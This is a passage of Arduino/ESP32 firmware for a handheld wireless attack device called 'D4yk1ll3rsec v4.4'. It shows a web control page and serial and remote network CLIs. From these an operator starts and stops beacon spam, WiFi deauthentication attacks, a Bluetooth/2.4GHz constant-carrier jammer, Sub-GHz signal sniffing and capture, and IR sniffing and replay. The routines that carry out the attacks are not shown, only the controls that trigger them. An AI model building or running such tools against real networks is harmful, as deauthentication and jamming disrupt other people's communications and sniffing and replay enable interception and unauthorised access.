  h += "<div class=s>BT:" + String(v) + "V " + String(battPercent(v)) + "% | NRF:" + (nrfConnected?"1":"0") + " | CC1101:" + (cc1101Connected?"1":"0") + " | IR:" + (irConnected?"1":"0") + " | SD:" + (sdReady?"OK":"NO") + "</div>";
  h += "<a href='/toggle?m=spam&v=" + String(!isSpamming) + "'>" + String(isSpamming?"[STOP]":"[START]") + " Beacon Spam</a>";
  h += "<a href='/toggle?m=deauth&v=" + String(!isDeauthing) + "'>" + String(isDeauthing?"[STOP]":"[START]") + " Deauth Attack</a>";
  h += "<a href='/toggle?m=btjam&v=" + String(!isNrfJamming) + "'>" + String(isNrfJamming?"[STOP]":"[START]") + " Bluetooth Jammer</a>";
  h += "<a href='/toggle?m=subsniff&v=" + String(!isSubSniffing) + "'>" + String(isSubSniffing?"[STOP]":"[START]") + " Sub-GHz Sniff</a>";
  h += "<a href='/toggle?m=irsniff&v=" + String(!isIrSniffing) + "'>" + String(isIrSniffing?"[STOP]":"[START]") + " IR Sniff</a>";
  h += "<a href='/toggle?m=irreplay&v=1'>[REPLAY] Last IR</a></body></html>";
  webServer.send(200, "text/html", h);
}

void handleToggle() {
  String m = webServer.arg("m"); bool v = webServer.arg("v") == "1";
  if (m == "spam") { isSpamming = v; if(v){isDeauthing=isAuthFlooding=isNrfJamming=false;} }
  else if (m == "deauth") { isDeauthing = v; if(v){isSpamming=isAuthFlooding=isNrfJamming=false;} }
  else if (m == "btjam") { if(nrfConnected){isNrfJamming=v; if(v){isSpamming=isDeauthing=isAuthFlooding=false;}} }
  else if (m == "subsniff") { isSubSniffing = v; if(!v && subDataLen>0) lastSubFile = saveSubCapture(); }
  else if (m == "irsniff") { isIrSniffing = v; }
  else if (m == "irreplay") { if(lastIrFile.length()) replayIr(lastIrFile); }
  webServer.send(302, "", "/");
}

void processSerialCommand() {
  while (Serial.available()) { char c = Serial.read();
    if (c == '\n' || c == '\r') { if (serialBuffer.length()) { executeCommand(serialBuffer); serialBuffer = ""; } }
    else serialBuffer += c; }
}

void processRemoteCLI() {
  if (cliServer.hasClient()) { if (cliClient) cliClient.stop(); cliClient = cliServer.available(); cliClient.println("D4yk1ll3rsec v4.4 CLI. Ketik 'help'."); cliClient.print("> "); }
  if (cliClient && cliClient.available()) {
    while (cliClient.available()) { char c = cliClient.read();
      if (c == '\n' || c == '\r') { if (cliBuffer.length()) { executeCommand(cliBuffer); cliBuffer = ""; if(cliClient.connected()) cliClient.print("> "); } }
      else cliBuffer += c; } }
}

void executeCommand(String cmd) {
  cmd.trim(); cmd.toLowerCase(); printOut("[CMD] "); printlnOut(cmd);
  if (cmd == "help" || cmd == "h") printlnOut("u/d/s/b/m | spam/deauth/btjam/subsniff/irsniff on|off | scan | bat | status | reboot");
  else if (cmd == "u") { if(currentMenu==MAIN_MENU){menuIndex=(menuIndex==0)?maxMenuItems-1:menuIndex-1; showMainMenu();} }
  else if (cmd == "d") { if(currentMenu==MAIN_MENU){menuIndex=(menuIndex==maxMenuItems-1)?0:menuIndex+1; showMainMenu();} }
  else if (cmd == "s") handleButton(3);
  else if (cmd == "b" || cmd == "back" || cmd == "m") { currentMenu=MAIN_MENU; isSpamming=isDeauthing=isAuthFlooding=isNrfJamming=isSubSniffing=isIrSniffing=false; showMainMenu(); }
  else if (cmd == "spam on") isSpamming = true; else if (cmd == "spam off") isSpamming = false;
  else if (cmd == "deauth on") isDeauthing = true; else if (cmd == "deauth off") isDeauthing = false;
  else if (cmd == "btjam on") { if(nrfConnected) isNrfJamming=true; } else if (cmd == "btjam off") { isNrfJamming=false; if(nrfConnected) radio.stopConstCarrier(); }
  else if (cmd == "subsniff on") isSubSniffing = true; 
  else if (cmd == "subsniff off") { isSubSniffing=false; if(subDataLen>0){lastSubFile=saveSubCapture(); printlnOut("[OK] Saved: "+lastSubFile);} }
  else if (cmd == "irsniff on") isIrSniffing = true; else if (cmd == "irsniff off") isIrSniffing = false;
  else if (cmd == "ir replay") { if(lastIrFile.length()) replayIr(lastIrFile); else printlnOut("[ERR] No IR capture"); }
  else if (cmd == "scan") performWifiScan();
  else if (cmd == "bat") { float v=battVoltage(); printlnOut("Volt: "+String(v)+" | "+String(battPercent(v))+"%"); }
  else if (cmd == "reboot") ESP.restart();
  else if (cmd == "status") {
    printlnOut("--- STATUS ---");
    printlnOut("Spam: "+String(isSpamming)+" | Deauth: "+String(isDeauthing)+" | BTJam: "+String(isNrfJamming));
    printlnOut("SubSniff: "+String(isSubSniffing)+" | IRSniff: "+String(isIrSniffing));
    printlnOut("Batt: "+String(battVoltage())+"V "+String(battPercent(battVoltage()))+"%");
    printlnOut("NRF: "+String(nrfConnected)+" | CC1101: "+String(cc1101Connected)+" | IR: "+String(irConnected)+" | SD: "+String(sdReady));
  }
  else printlnOut("[ERR] Ketik 'help'");
}
